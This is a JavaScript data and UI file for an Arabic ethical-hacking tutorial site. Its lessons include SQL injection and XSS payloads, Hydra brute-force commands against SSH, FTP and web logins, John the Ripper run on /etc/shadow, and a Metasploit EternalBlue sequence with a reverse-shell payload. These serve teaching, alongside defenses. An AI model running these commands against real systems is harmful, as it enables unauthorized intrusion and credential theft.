// ==================== EDUCATIONAL CONTENT DATA ==================== 
const courses = [
    {
        id: 1,
        title: "أساسيات Linux",
        icon: "🐧",
        description: "تعلم أساسيات نظام Linux والأوامر الأساسية",
        lessons: [
            {
                id: 1,
                title: "مقدمة عن Linux",
                xp: 10,
                content: `
                    <h3>ما هو Linux؟</h3>
                    <p>Linux هو نظام تشغيل مفتوح المصدر قوي وآمن يستخدم في الخوادم والأجهزة الشخصية والأجهزة المدمجة.</p>
                    
                    <h3>لماذا Linux مهم للهكرز؟</h3>
                    <ul>
                        <li>معظم الخوادم تعمل على Linux</li>
                        <li>أدوات الاختراق الأخلاقي مبنية على Linux</li>
                        <li>التحكم الكامل والشفافية في النظام</li>
                        <li>أمان عالي عند الاستخدام الصحيح</li>
                    </ul>
                    
                    <h3>توزيعات Linux الشهيرة</h3>
                    <ul>
                        <li><strong>Ubuntu:</strong> سهلة الاستخدام وموثوقة</li>
                        <li><strong>Kali Linux:</strong> مخصصة لاختبار الاختراق الأخلاقي</li>
                        <li><strong>Debian:</strong> مستقرة وآمنة</li>
                        <li><strong>CentOS:</strong> تستخدم في الخوادم</li>
                    </ul>
                `,
                tools: [
                    { name: "Terminal", description: "واجهة سطر الأوامر الأساسية" }
                ]
            },
            {
                id: 2,
                title: "الملفات والمجلدات",
                xp: 15,
                content: `
                    <h3>هيكل نظام الملفات في Linux</h3>
                    <p>Linux يستخدم هيكل ملفات هرمي يبدأ من جذر النظام /</p>
                    
                    <h3>المجلدات الأساسية</h3>
                    <ul>
                        <li><strong>/:</strong> جذر النظام</li>
                        <li><strong>/home:</strong> ملفات المستخدمين</li>
                        <li><strong>/root:</strong> ملفات المسؤول</li>
                        <li><strong>/etc:</strong> ملفات الإعدادات</li>
                        <li><strong>/var:</strong> البيانات المتغيرة</li>
                        <li><strong>/tmp:</strong> الملفات المؤقتة</li>
                    </ul>
                `,
                code: `
# عرض محتويات المجلد الحالي
ls

# عرض محتويات مفصل
ls -la

# الانتقال إلى مجلد
cd /home

# الرجوع إلى المجلد السابق
cd ..

# عرض المجلد الحالي
pwd
                `,
                tools: [
                    { name: "ls", description: "عرض محتويات المجلد" },
                    { name: "cd", description: "تغيير المجلد" }
                ]
            },
            {
                id: 3,
                title: "الأذونات والملكية",
                xp: 20,
                content: `
                    <h3>نظام الأذونات في Linux</h3>
                    <p>كل ملف في Linux له ثلاث أنواع من الأذونات: قراءة (r)، كتابة (w)، تنفيذ (x)</p>
                    
                    <h3>أنواع المستخدمين</h3>
                    <ul>
                        <li><strong>Owner:</strong> مالك الملف</li>
                        <li><strong>Group:</strong> مجموعة المستخدمين</li>
                        <li><strong>Others:</strong> باقي المستخدمين</li>
                    </ul>
                    
                    <h3>فهم الأذونات</h3>
                    <p>مثال: -rwxr-xr-x</p>
                    <ul>
                        <li>- = نوع الملف (- للملف، d للمجلد)</li>
                        <li>rwx = أذونات المالك (قراءة، كتابة، تنفيذ)</li>
                        <li>r-x = أذونات المجموعة</li>
                        <li>r-x = أذونات الآخرين</li>
                    </ul>
                `,
                code: `
# تغيير الأذونات (chmod)
chmod 755 filename

# تغيير المالك
chown user:group filename

# تغيير المجموعة فقط
chgrp group filename

# عرض الأذونات
ls -l filename
                `,
                tools: [
                    { name: "chmod", description: "تغيير الأذونات" },
                    { name: "chown", description: "تغيير المالك" }
                ]
            },
            {
                id: 4,
                title: "العمليات والخدمات",
                xp: 15,
                content: `
                    <h3>إدارة العمليات</h3>
                    <p>العمليات هي برامج قيد التشغيل في النظام</p>
                    
                    <h3>أنواع العمليات</h3>
                    <ul>
                        <li><strong>Foreground:</strong> عمليات في المقدمة</li>
                        <li><strong>Background:</strong> عمليات في الخلفية</li>
                        <li><strong>Daemon:</strong> خدمات تعمل باستمرار</li>
                    </ul>
                `,
                code: `
# عرض العمليات الجارية
ps aux

# عرض العمليات بشكل ديناميكي
top

# البحث عن عملية معينة
ps aux | grep process_name

# إيقاف عملية
kill -9 PID

# إرسال إشارة للعملية
kill -SIGTERM PID
                `,
                tools: [
                    { name: "ps", description: "عرض العمليات" },
                    { name: "kill", description: "إيقاف العمليات" }
                ]
            }
        ]
    },
    {
        id: 2,
        title: "الشبكات والبروتوكولات",
        icon: "🌐",
        description: "فهم أساسيات الشبكات والبروتوكولات الشهيرة",
        lessons: [
            {
                id: 1,
                title: "مقدمة عن الشبكات",
                xp: 10,
                content: `
                    <h3>ما هي الشبكات؟</h3>
                    <p>الشبكات هي مجموعة من الأجهزة المتصلة ببعضها لتبادل البيانات</p>
                    
                    <h3>أنواع الشبكات</h3>
                    <ul>
                        <li><strong>LAN:</strong> شبكة محلية (مكتب، منزل)</li>
                        <li><strong>WAN:</strong> شبكة عريضة (الإنترنت)</li>
                        <li><strong>MAN:</strong> شبكة متوسطة (مدينة)</li>
                    </ul>
                `,
                tools: [
                    { name: "ifconfig", description: "عرض معلومات الشبكة" }
                ]
            },
            {
                id: 2,
                title: "بروتوكول TCP/IP",
                xp: 20,
                content: `
                    <h3>نموذج TCP/IP</h3>
                    <p>TCP/IP هو أساس الإنترنت ويتكون من 4 طبقات</p>
                    
                    <h3>الطبقات الأربع</h3>
                    <ul>
                        <li><strong>Application Layer:</strong> HTTP, HTTPS, FTP, SSH</li>
                        <li><strong>Transport Layer:</strong> TCP, UDP</li>
                        <li><strong>Internet Layer:</strong> IP, ICMP</li>
                        <li><strong>Link Layer:</strong> Ethernet, WiFi</li>
                    </ul>
                `,
                code: `
# اختبار الاتصال
ping google.com

# تتبع المسار
traceroute google.com

# عرض معلومات DNS
nslookup google.com

# عرض جميع الاتصالات
netstat -an
                `,
                tools: [
                    { name: "ping", description: "اختبار الاتصال" },
                    { name: "traceroute", description: "تتبع المسار" }
                ]
            },
            {
                id: 3,
                title: "عناوين IP والمنافذ",
                xp: 15,
                content: `
                    <h3>عناوين IP</h3>
                    <p>كل جهاز على الشبكة له عنوان IP فريد</p>
                    
                    <h3>أنواع عناوين IP</h3>
                    <ul>
                        <li><strong>IPv4:</strong> 32 بت (مثال: 192.168.1.1)</li>
                        <li><strong>IPv6:</strong> 128 بت (مثال: 2001:0db8:85a3:0000)</li>
                    </ul>
                    
                    <h3>المنافذ الشهيرة</h3>
                    <ul>
                        <li><strong>80:</strong> HTTP</li>
                        <li><strong>443:</strong> HTTPS</li>
                        <li><strong>22:</strong> SSH</li>
                        <li><strong>21:</strong> FTP</li>
                        <li><strong>3306:</strong> MySQL</li>
                    </ul>
                `,
                code: `
# عرض عنوان IP
hostname -I

# عرض معلومات الشبكة
ifconfig

# اختبار الاتصال بمنفذ معين
telnet google.com 80

# فحص المنافذ المفتوحة
ss -tuln
                `,
                tools: [
                    { name: "ifconfig", description: "عرض معلومات الشبكة" },
                    { name: "netstat", description: "عرض الاتصالات" }
                ]
            },
            {
                id: 4,
                title: "أدوات الشبكة",
                xp: 20,
                content: `
                    <h3>أدوات فحص الشبكات</h3>
                    <p>أدوات مهمة لفهم وتحليل الشبكات</p>
                    
                    <h3>الأدوات الأساسية</h3>
                    <ul>
                        <li><strong>Nmap:</strong> فحص المنافذ والخدمات</li>
                        <li><strong>Wireshark:</strong> تحليل حزم الشبكة</li>
                        <li><strong>tcpdump:</strong> التقاط حزم الشبكة</li>
                    </ul>
                `,
                code: `
# فحص المنافذ المفتوحة
nmap -p- 192.168.1.1

# فحص الخدمات
nmap -sV 192.168.1.1

# التقاط حزم الشبكة
tcpdump -i eth0

# حفظ الحزم في ملف
tcpdump -i eth0 -w capture.pcap
                `,
                tools: [
                    { name: "nmap", description: "فحص الشبكات" },
                    { name: "tcpdump", description: "التقاط الحزم" }
                ]
            }
        ]
    },
    {
        id: 3,
        title: "اختبار الاختراق الويب",
        icon: "🕷️",
        description: "تقنيات اختبار الويب والثغرات الشهيرة",
        lessons: [
            {
                id: 1,
                title: "SQL Injection",
                xp: 25,
                content: `
                    <h3>ما هي SQL Injection؟</h3>
                    <p>SQL Injection هي تقنية لإدراج أوامر SQL ضارة في المدخلات</p>
                    
                    <h3>كيف تعمل؟</h3>
                    <p>عندما لا يتم التحقق من المدخلات بشكل صحيح، يمكن للمهاجم إدراج أوامر SQL</p>
                    
                    <h3>مثال على الهجوم</h3>
                    <p>بدلاً من إدخال اسم مستخدم عادي، يدخل: ' OR '1'='1</p>
                    
                    <h3>الدفاع</h3>
                    <ul>
                        <li>استخدام Prepared Statements</li>
                        <li>التحقق من المدخلات</li>
                        <li>استخدام ORM Frameworks</li>
                        <li>تقليل الصلاحيات</li>
                    </ul>
                `,
                code: `
# مثال على كود آمن (PHP)
$stmt = $pdo->prepare("SELECT * FROM users WHERE username = ?");
$stmt->execute([$username]);

# مثال على كود غير آمن
$query = "SELECT * FROM users WHERE username = '$username'";

# اختبار SQL Injection
sqlmap -u "http://target.com/login.php?user=admin" --dbs
                `,
                tools: [
                    { name: "sqlmap", description: "اختبار SQL Injection" },
                    { name: "Burp Suite", description: "اختبار الويب" }
                ]
            },
            {
                id: 2,
                title: "XSS (Cross Site Scripting)",
                xp: 20,
                content: `
                    <h3>ما هي XSS؟</h3>
                    <p>XSS تسمح بتنفيذ أكواد JavaScript على متصفح المستخدم</p>
                    
                    <h3>أنواع XSS</h3>
                    <ul>
                        <li><strong>Stored XSS:</strong> الكود يُحفظ في قاعدة البيانات</li>
                        <li><strong>Reflected XSS:</strong> الكود يُعاد في الرد</li>
                        <li><strong>DOM XSS:</strong> الكود يؤثر على DOM</li>
                    </ul>
                    
                    <h3>الدفاع</h3>
                    <ul>
                        <li>تنظيف المدخلات</li>
                        <li>ترميز المخرجات</li>
                        <li>استخدام Content Security Policy</li>
                    </ul>
                `,
                code: `
# مثال على XSS
<script>alert('XSS')</script>

# اختبار XSS
<img src=x onerror="alert('XSS')">

# كود آمن
$output = htmlspecialchars($user_input, ENT_QUOTES);
                `,
                tools: [
                    { name: "Burp Suite", description: "اختبار XSS" }
                ]
            },
            {
                id: 3,
                title: "CSRF والهجمات الأخرى",
                xp: 15,
                content: `
                    <h3>CSRF (Cross Site Request Forgery)</h3>
                    <p>CSRF تجبر المستخدم على تنفيذ إجراءات غير مقصودة</p>
                    
                    <h3>الدفاع</h3>
                    <ul>
                        <li>استخدام CSRF Tokens</li>
                        <li>التحقق من Referer Header</li>
                        <li>استخدام SameSite Cookies</li>
                    </ul>
                `,
                code: `
# إضافة CSRF Token
<form method="POST">
    <input type="hidden" name="csrf_token" value="<?php echo $_SESSION['csrf_token']; ?>">
    <input type="submit">
</form>

# التحقق من Token
if ($_POST['csrf_token'] !== $_SESSION['csrf_token']) {
    die('CSRF Token Invalid');
}
                `,
                tools: [
                    { name: "Burp Suite", description: "اختبار الويب" }
                ]
            },
            {
                id: 4,
                title: "أدوات اختبار الويب",
                xp: 20,
                content: `
                    <h3>أدوات اختبار الويب الأساسية</h3>
                    <ul>
                        <li><strong>Burp Suite:</strong> أداة شاملة لاختبار الويب</li>
                        <li><strong>OWASP ZAP:</strong> أداة مفتوحة المصدر</li>
                        <li><strong>sqlmap:</strong> اختبار SQL Injection</li>
                        <li><strong>nikto:</strong> فحص الخوادم</li>
                    </ul>
                `,
                code: `
# استخدام Burp Suite
# 1. فتح Burp Suite
# 2. تفعيل Proxy
# 3. تصفح الموقع
# 4. فحص الطلبات والردود

# استخدام OWASP ZAP
zaproxy -cmd -quickurl http://target.com
                `,
                tools: [
                    { name: "Burp Suite", description: "اختبار الويب" },
                    { name: "OWASP ZAP", description: "فحص الثغرات" }
                ]
            }
        ]
    },
    {
        id: 4,
        title: "التشفير والتجزئة",
        icon: "🔐",
        description: "فهم أساسيات التشفير والخوارزميات",
        lessons: [
            {
                id: 1,
                title: "أساسيات التشفير",
                xp: 15,
                content: `
                    <h3>ما هو التشفير؟</h3>
                    <p>التشفير هو تحويل البيانات إلى صيغة غير مفهومة بدون مفتاح</p>
                    
                    <h3>أنواع التشفير</h3>
                    <ul>
                        <li><strong>التشفير المتماثل:</strong> نفس المفتاح للتشفير وفك التشفير</li>
                        <li><strong>التشفير غير المتماثل:</strong> مفتاحين مختلفين</li>
                    </ul>
                `,
                tools: [
                    { name: "OpenSSL", description: "أداة التشفير" }
                ]
            },
            {
                id: 2,
                title: "خوارزميات التشفير",
                xp: 20,
                content: `
                    <h3>خوارزميات التشفير المتماثل</h3>
                    <ul>
                        <li><strong>AES:</strong> المعيار الحالي (256 بت)</li>
                        <li><strong>DES:</strong> قديمة وغير آمنة</li>
                        <li><strong>3DES:</strong> نسخة محسنة من DES</li>
                    </ul>
                    
                    <h3>خوارزميات التشفير غير المتماثل</h3>
                    <ul>
                        <li><strong>RSA:</strong> الأكثر استخداماً</li>
                        <li><strong>ECC:</strong> أكثر كفاءة</li>
                    </ul>
                `,
                code: `
# تشفير ملف بـ AES
openssl enc -aes-256-cbc -in file.txt -out file.enc

# فك تشفير ملف
openssl enc -d -aes-256-cbc -in file.enc -out file.txt

# إنشاء مفتاح RSA
openssl genrsa -out private.key 2048
openssl rsa -in private.key -pubout -out public.key
                `,
                tools: [
                    { name: "OpenSSL", description: "أداة التشفير" }
                ]
            },
            {
                id: 3,
                title: "دوال التجزئة",
                xp: 15,
                content: `
                    <h3>ما هي التجزئة؟</h3>
                    <p>التجزئة تحول البيانات إلى قيمة ثابتة الطول بطريقة لا يمكن عكسها</p>
                    
                    <h3>خوارزميات التجزئة</h3>
                    <ul>
                        <li><strong>MD5:</strong> 128 بت (غير آمنة)</li>
                        <li><strong>SHA-1:</strong> 160 بت (غير آمنة)</li>
                        <li><strong>SHA-256:</strong> 256 بت (آمنة)</li>
                        <li><strong>bcrypt:</strong> مع Salting</li>
                    </ul>
                `,
                code: `
# حساب MD5
echo -n "password" | md5sum

# حساب SHA-256
echo -n "password" | sha256sum

# استخدام bcrypt (Python)
import bcrypt
hashed = bcrypt.hashpw(b"password", bcrypt.gensalt())
                `,
                tools: [
                    { name: "hashcat", description: "كسر الهاشات" }
                ]
            },
            {
                id: 4,
                title: "الشهادات الرقمية",
                xp: 20,
                content: `
                    <h3>الشهادات الرقمية</h3>
                    <p>الشهادات تثبت هوية الجهات على الإنترنت</p>
                    
                    <h3>SSL/TLS</h3>
                    <ul>
                        <li>تشفير الاتصال بين العميل والخادم</li>
                        <li>التحقق من هوية الخادم</li>
                        <li>ضمان عدم التعديل على البيانات</li>
                    </ul>
                `,
                code: `
# إنشاء شهادة ذاتية
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365

# عرض معلومات الشهادة
openssl x509 -in cert.pem -text -noout

# التحقق من شهادة الموقع
openssl s_client -connect google.com:443
                `,
                tools: [
                    { name: "OpenSSL", description: "أداة التشفير" }
                ]
            }
        ]
    },
    {
        id: 5,
        title: "كسر كلمات المرور",
        icon: "🔑",
        description: "تقنيات اختبار قوة كلمات المرور",
        lessons: [
            {
                id: 1,
                title: "أنواع الهجمات",
                xp: 20,
                content: `
                    <h3>أنواع هجمات كسر كلمات المرور</h3>
                    <ul>
                        <li><strong>Brute Force:</strong> تجربة جميع الاحتمالات</li>
                        <li><strong>Dictionary Attack:</strong> استخدام قاموس</li>
                        <li><strong>Rainbow Tables:</strong> جداول مسبقة الحساب</li>
                        <li><strong>Hybrid Attack:</strong> مزيج من الطرق</li>
                    </ul>
                    
                    <h3>الدفاع</h3>
                    <ul>
                        <li>كلمات مرور قوية (12+ حرف)</li>
                        <li>استخدام Salting</li>
                        <li>تحديد محاولات الدخول</li>
                    </ul>
                `,
                tools: [
                    { name: "John the Ripper", description: "كسر كلمات المرور" }
                ]
            },
            {
                id: 2,
                title: "أدوات كسر كلمات المرور",
                xp: 25,
                content: `
                    <h3>أدوات شهيرة</h3>
                    <ul>
                        <li><strong>John the Ripper:</strong> الأداة الأقوى</li>
                        <li><strong>Hashcat:</strong> استخدام GPU</li>
                        <li><strong>Hydra:</strong> هجمات على الخدمات</li>
                        <li><strong>Medusa:</strong> متوازي الخيوط</li>
                    </ul>
                `,
                code: `
# استخدام John the Ripper
john --wordlist=wordlist.txt hashes.txt

# استخدام Hashcat
hashcat -m 0 hashes.txt wordlist.txt

# هجوم Brute Force مع Hydra
hydra -l admin -P wordlist.txt ssh://target.com

# هجوم على خدمة FTP
hydra -l user -P wordlist.txt ftp://target.com
                `,
                tools: [
                    { name: "John the Ripper", description: "كسر الهاشات" },
                    { name: "Hashcat", description: "كسر الهاشات بـ GPU" },
                    { name: "Hydra", description: "هجمات على الخدمات" }
                ]
            },
            {
                id: 3,
                title: "كلمات المرور القوية",
                xp: 15,
                content: `
                    <h3>معايير كلمة المرور القوية</h3>
                    <ul>
                        <li>12 حرف على الأقل</li>
                        <li>مزيج من الأحرف الكبيرة والصغيرة</li>
                        <li>أرقام ورموز خاصة</li>
                        <li>لا تحتوي على معلومات شخصية</li>
                    </ul>
                    
                    <h3>مثال على كلمة مرور قوية</h3>
                    <p>Tr0ub4dor&3#@!xK9</p>
                `,
                tools: [
                    { name: "Password Generator", description: "توليد كلمات مرور" }
                ]
            },
            {
                id: 4,
                title: "Salting و Hashing",
                xp: 20,
                content: `
                    <h3>Salting</h3>
                    <p>إضافة قيمة عشوائية قبل التجزئة لمنع Rainbow Tables</p>
                    
                    <h3>Hashing</h3>
                    <p>تحويل كلمة المرور إلى قيمة ثابتة الطول</p>
                    
                    <h3>أفضل الممارسات</h3>
                    <ul>
                        <li>استخدام bcrypt أو Argon2</li>
                        <li>Salt عشوائي لكل كلمة مرور</li>
                        <li>عدم تخزين كلمات المرور بشكل نصي</li>
                    </ul>
                `,
                code: `
# استخدام bcrypt (Python)
import bcrypt
password = b"password123"
salt = bcrypt.gensalt()
hashed = bcrypt.hashpw(password, salt)

# التحقق من كلمة المرور
if bcrypt.checkpw(password, hashed):
    print("Password is correct")
                `,
                tools: [
                    { name: "bcrypt", description: "تشفير كلمات المرور" }
                ]
            }
        ]
    }
];

const tools = [
    {
        id: 1,
        name: "Nmap",
        icon: "🔍",
        category: "Network Scanning",
        description: "فحص الشبكات والمنافذ",
        installation: `
# على Ubuntu/Debian
sudo apt-get install nmap

# على Termux
pkg install nmap
        `,
        usage: `
# فحص المنافذ المفتوحة
nmap target.com

# فحص نطاق من المنافذ
nmap -p 1-1000 target.com

# فحص الخدمات والإصدارات
nmap -sV target.com

# فحص شامل
nmap -A target.com
        `,
        examples: `
# مثال 1: فحص جهاز محلي
nmap 192.168.1.1

# مثال 2: فحص نطاق IP
nmap 192.168.1.0/24

# مثال 3: حفظ النتائج
nmap -oN results.txt target.com
        `
    },
    {
        id: 2,
        name: "Metasploit",
        icon: "⚔️",
        category: "Exploitation",
        description: "إطار عمل الاختراق الأخلاقي",
        installation: `
# على Ubuntu/Debian
sudo apt-get install metasploit-framework

# على Termux
pkg install metasploit
        `,
        usage: `
# تشغيل Metasploit
msfconsole

# البحث عن exploit
search apache

# استخدام exploit
use exploit/windows/smb/ms17_010_eternalblue

# عرض الخيارات
show options

# تعيين الهدف
set RHOST target.com
        `,
        examples: `
# مثال 1: استخدام exploit
use exploit/windows/smb/ms17_010_eternalblue
set RHOST 192.168.1.100
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 192.168.1.50
exploit

# مثال 2: استخدام auxiliary module
use auxiliary/scanner/smb/smb_version
set RHOST 192.168.1.100
run
        `
    },
    {
        id: 3,
        name: "Burp Suite",
        icon: "🔐",
        category: "Web Testing",
        description: "اختبار تطبيقات الويب",
        installation: `
# تحميل من الموقع الرسمي
https://portswigger.net/burp

# على Linux
chmod +x burpsuite_community_linux_v*.sh
./burpsuite_community_linux_v*.sh
        `,
        usage: `
# تشغيل Burp Suite
# 1. فتح التطبيق
# 2. تفعيل Proxy على المتصفح
# 3. تصفح الموقع
# 4. فحص الطلبات في Intercept

# إعدادات Proxy
Host: 127.0.0.1
Port: 8080
        `,
        examples: `
# مثال 1: اختبار SQL Injection
# 1. فتح Burp Suite
# 2. تصفح الموقع المستهدف
# 3. اختبار المدخلات بـ ' OR '1'='1
# 4. مراقبة الرد

# مثال 2: اختبار XSS
# 1. البحث عن حقول الإدخال
# 2. إدخال <script>alert('XSS')</script>
# 3. التحقق من التنفيذ
        `
    },
    {
        id: 4,
        name: "Wireshark",
        icon: "📡",
        category: "Network Analysis",
        description: "تحليل حزم الشبكة",
        installation: `
# على Ubuntu/Debian
sudo apt-get install wireshark

# على Termux
pkg install wireshark
        `,
        usage: `
# تشغيل Wireshark
wireshark

# التقاط على واجهة معينة
# 1. اختر الواجهة
# 2. اضغط Start
# 3. ابدأ التصفح

# تطبيق فلتر
# في حقل Filter اكتب:
tcp.port == 80
ip.src == 192.168.1.1
        `,
        examples: `
# مثال 1: التقاط حركة HTTP
# 1. ابدأ التقاط
# 2. افتح موقع ويب
# 3. ابحث عن HTTP packets

# مثال 2: تحليل DNS
# استخدم فلتر: dns
# لاحظ استعلامات DNS
        `
    },
    {
        id: 5,
        name: "John the Ripper",
        icon: "🔑",
        category: "Password Cracking",
        description: "كسر كلمات المرور والهاشات",
        installation: `
# على Ubuntu/Debian
sudo apt-get install john

# على Termux
pkg install john
        `,
        usage: `
# كسر ملف /etc/shadow
john /etc/shadow

# استخدام قاموس
john --wordlist=wordlist.txt hashes.txt

# عرض النتائج
john --show hashes.txt

# كسر بـ Brute Force
john --incremental hashes.txt
        `,
        examples: `
# مثال 1: كسر هاش MD5
# حفظ الهاش في ملف: hash.txt
john --format=raw-md5 hash.txt

# مثال 2: كسر هاش SHA-256
john --format=sha256crypt hash.txt

# مثال 3: استخدام قاموس مخصص
john --wordlist=custom.txt --format=md5crypt hash.txt
        `
    },
    {
        id: 6,
        name: "Hydra",
        icon: "💧",
        category: "Brute Force",
        description: "هجمات Brute Force على الخدمات",
        installation: `
# على Ubuntu/Debian
sudo apt-get install hydra

# على Termux
pkg install hydra
        `,
        usage: `
# هجوم على SSH
hydra -l user -P wordlist.txt ssh://target.com

# هجوم على FTP
hydra -l admin -P wordlist.txt ftp://target.com

# هجوم على HTTP
hydra -l admin -P wordlist.txt http-post-form://target.com:"/login.php:user=^USER^&pass=^PASS^:F=Login failed"

# استخدام قاموس مخصص
hydra -L users.txt -P passwords.txt ssh://target.com
        `,
        examples: `
# مثال 1: هجوم على SSH
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://192.168.1.100

# مثال 2: هجوم على HTTP
hydra -l admin -P wordlist.txt http-post-form://target.com:"/admin/login.php:username=^USER^&password=^PASS^:F=Invalid"

# مثال 3: هجوم متعدد الخيوط
hydra -l admin -P wordlist.txt -t 4 ssh://target.com
        `
    }
];

// ==================== STATE ==================== 
let userState = {
    xp: 0,
    maxXP: 200,
    level: 'مبتدئ',
    completedLessons: [],
    totalLessons: 0
};

let currentCourse = null;
let currentLesson = null;

// ==================== INITIALIZATION ==================== 
document.addEventListener('DOMContentLoaded', () => {
    initializeMatrixRain();
    renderCourses();
    renderTools();
    updateUI();
    loadUserState();
    calculateTotalLessons();
});

function calculateTotalLessons() {
    userState.totalLessons = courses.reduce((sum, course) => sum + course.lessons.length, 0);
}

// ==================== MATRIX RAIN ==================== 
function initializeMatrixRain() {
    // تأثير Matrix Rain
}

// ==================== COURSES RENDERING ==================== 
function renderCourses() {
    const coursesGrid = document.getElementById('courses-grid');
    coursesGrid.innerHTML = '';

    courses.forEach(course => {
        const lessonsCount = course.lessons.length;
        const completedCount = course.lessons.filter(l => userState.completedLessons.includes(l.id)).length;
        
        const card = document.createElement('div');
        card.className = 'course-card';
        card.innerHTML = `
            <div class="course-icon">${course.icon}</div>
            <h3>${course.title}</h3>
            <p>${course.description}</p>
            <span class="course-lessons-count">${completedCount}/${lessonsCount} دروس</span>
        `;
        card.onclick = () => openCourseModal(course);
        coursesGrid.appendChild(card);
    });
}

function renderTools() {
    const toolsGrid = document.getElementById('tools-grid');
    toolsGrid.innerHTML = '';

    tools.forEach(tool => {
        const card = document.createElement('div');
        card.className = 'tool-card';
        card.innerHTML = `
            <div class="tool-icon">${tool.icon}</div>
            <h3>${tool.name}</h3>
            <p>${tool.description}</p>
            <span class="tool-category">${tool.category}</span>
        `;
        card.onclick = () => openToolModal(tool);
        toolsGrid.appendChild(card);
    });
}

// ==================== MODAL FUNCTIONS ==================== 
function openCourseModal(course) {
    currentCourse = course;
    document.getElementById('modal-title').textContent = course.title;
    document.getElementById('modal-description').textContent = course.description;

    const lessonsContainer = document.getElementById('lessons-container');
    lessonsContainer.innerHTML = '';

    course.lessons.forEach((lesson) => {
        const lessonDiv = document.createElement('div');
        lessonDiv.className = 'lesson-item';
        if (userState.completedLessons.includes(lesson.id)) {
            lessonDiv.classList.add('completed');
        }
        lessonDiv.innerHTML = `<div class="lesson-title">${lesson.title}</div>`;
        lessonDiv.onclick = () => openLessonModal(lesson);
        lessonsContainer.appendChild(lessonDiv);
    });

    document.getElementById('course-modal').classList.add('active');
}

function closeCourseModal() {
    document.getElementById('course-modal').classList.remove('active');
}

function openLessonModal(lesson) {
    currentLesson = lesson;
    closeCourseModal();
    
    document.getElementById('lesson-title').textContent = lesson.title;
    document.getElementById('lesson-xp').textContent = `+${lesson.xp} XP`;
    document.getElementById('lesson-content').innerHTML = lesson.content;
    
    const codeSection = document.getElementById('lesson-code-section');
    if (lesson.code) {
        codeSection.innerHTML = `
            <div class="code-label">أمثلة الأوامر:</div>
            <div class="code-block"><code>${lesson.code.trim()}</code></div>
        `;
    } else {
        codeSection.innerHTML = '';
    }
    
    const toolsSection = document.getElementById('lesson-tools-section');
    if (lesson.tools && lesson.tools.length > 0) {
        let toolsHTML = '<div class="tool-section-title">الأدوات المستخدمة:</div>';
        lesson.tools.forEach(tool => {
            toolsHTML += `<p class="tool-section-content"><strong>${tool.name}:</strong> ${tool.description}</p>`;
        });
        toolsSection.innerHTML = toolsHTML;
    } else {
        toolsSection.innerHTML = '';
    }
    
    document.getElementById('lesson-modal').classList.add('active');
}

function closeLessonModal() {
    document.getElementById('lesson-modal').classList.remove('active');
}

function completeLesson() {
    if (currentLesson && !userState.completedLessons.includes(currentLesson.id)) {
        userState.completedLessons.push(currentLesson.id);
        userState.xp += currentLesson.xp;
        
        if (userState.xp > userState.maxXP) {
            userState.xp = userState.maxXP;
        }
        
        updateLevel();
        updateUI();
        closeLessonModal();
        renderCourses();
    }
}

// ==================== TOOL MODAL ==================== 
function openToolModal(tool) {
    document.getElementById('tool-title').textContent = tool.name;
    document.getElementById('tool-description').textContent = tool.description;
    
    document.getElementById('tool-installation').innerHTML = `
        <div class="tool-section-title">التثبيت:</div>
        <div class="code-block"><code>${tool.installation.trim()}</code></div>
    `;
    
    document.getElementById('tool-usage').innerHTML = `
        <div class="tool-section-title">الاستخدام:</div>
        <div class="code-block"><code>${tool.usage.trim()}</code></div>
    `;
    
    document.getElementById('tool-examples').innerHTML = `
        <div class="tool-section-title">أمثلة:</div>
        <div class="code-block"><code>${tool.examples.trim()}</code></div>
    `;
    
    document.getElementById('tool-modal').classList.add('active');
}

function closeToolModal() {
    document.getElementById('tool-modal').classList.remove('active');
}

// ==================== LEVEL & XP ==================== 
function updateLevel() {
    const percentage = (userState.xp / userState.maxXP) * 100;
    
    if (percentage >= 90) {
        userState.level = 'سيد الهكر';
    } else if (percentage >= 70) {
        userState.level = 'محترف';
    } else if (percentage >= 50) {
        userState.level = 'متقدم';
    } else if (percentage >= 25) {
        userState.level = 'متوسط';
    } else {
        userState.level = 'مبتدئ';
    }
}

// ==================== UI UPDATE ==================== 
function updateUI() {
    // تحديث الـ Navbar
    document.getElementById('xp-display').textContent = userState.xp;
    document.getElementById('level-display').textContent = userState.level;

    // تحديث الملف الشخصي
    document.getElementById('profile-xp').textContent = userState.xp;
    document.getElementById('profile-level').textContent = userState.level;
    document.getElementById('profile-completed').textContent = userState.completedLessons.length;

    // تحديث التقدم
    updateProgressDetails();

    // حفظ الحالة
    saveUserState();
}

function updateProgressDetails() {
    const progressDetails = document.getElementById('progress-details');
    progressDetails.innerHTML = '';

    courses.forEach(course => {
        const completedLessons = course.lessons.filter(l => userState.completedLessons.includes(l.id)).length;
        const totalLessons = course.lessons.length;
        const percentage = (completedLessons / totalLessons) * 100;

        const progressHTML = `
            <div class="course-progress">
                <div class="course-progress-title">${course.title}</div>
                <div class="progress-bar">
                    <div class="progress-fill" style="width: ${percentage}%"></div>
                </div>
                <div class="progress-text">${completedLessons}/${totalLessons} دروس مكتملة</div>
            </div>
        `;
        progressDetails.innerHTML += progressHTML;
    });
}

// ==================== LOCAL STORAGE ==================== 
function saveUserState() {
    localStorage.setItem('hackerAcademyState', JSON.stringify(userState));
}

function loadUserState() {
    const saved = localStorage.getItem('hackerAcademyState');
    if (saved) {
        const loadedState = JSON.parse(saved);
        userState = { ...userState, ...loadedState };
        updateUI();
        renderCourses();
    }
}

